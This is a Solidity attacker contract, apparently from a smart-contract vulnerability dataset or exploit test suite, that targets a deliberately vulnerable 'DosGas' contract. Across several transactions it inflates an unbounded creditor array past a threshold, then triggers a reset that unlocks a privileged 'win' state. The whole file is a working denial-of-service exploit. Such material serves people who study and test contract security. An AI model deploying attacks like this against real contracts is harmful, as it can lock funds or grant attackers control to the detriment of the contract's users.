pragma solidity ^0.4.24;
import "../dataset/denial_of_service/dos_address.sol";

contract DosGasAttacker {
    DosGas public target;

    constructor(address _target) public {
        target = DosGas(_target);
    }

    // Each batch is a SEPARATE transaction so we stay under the block gas
    // limit while still abusing the unbounded array growth across txs.
    function addBatch() public {
        target.addCreditors(); // +350 creditors per call
    }

    // Once past the 1500 threshold, flip the privileged "win" state.
    function finish() public {
        target.emptyCreditors();
    }

    function won() public view returns (bool) {
        return target.iWin();
    }
}
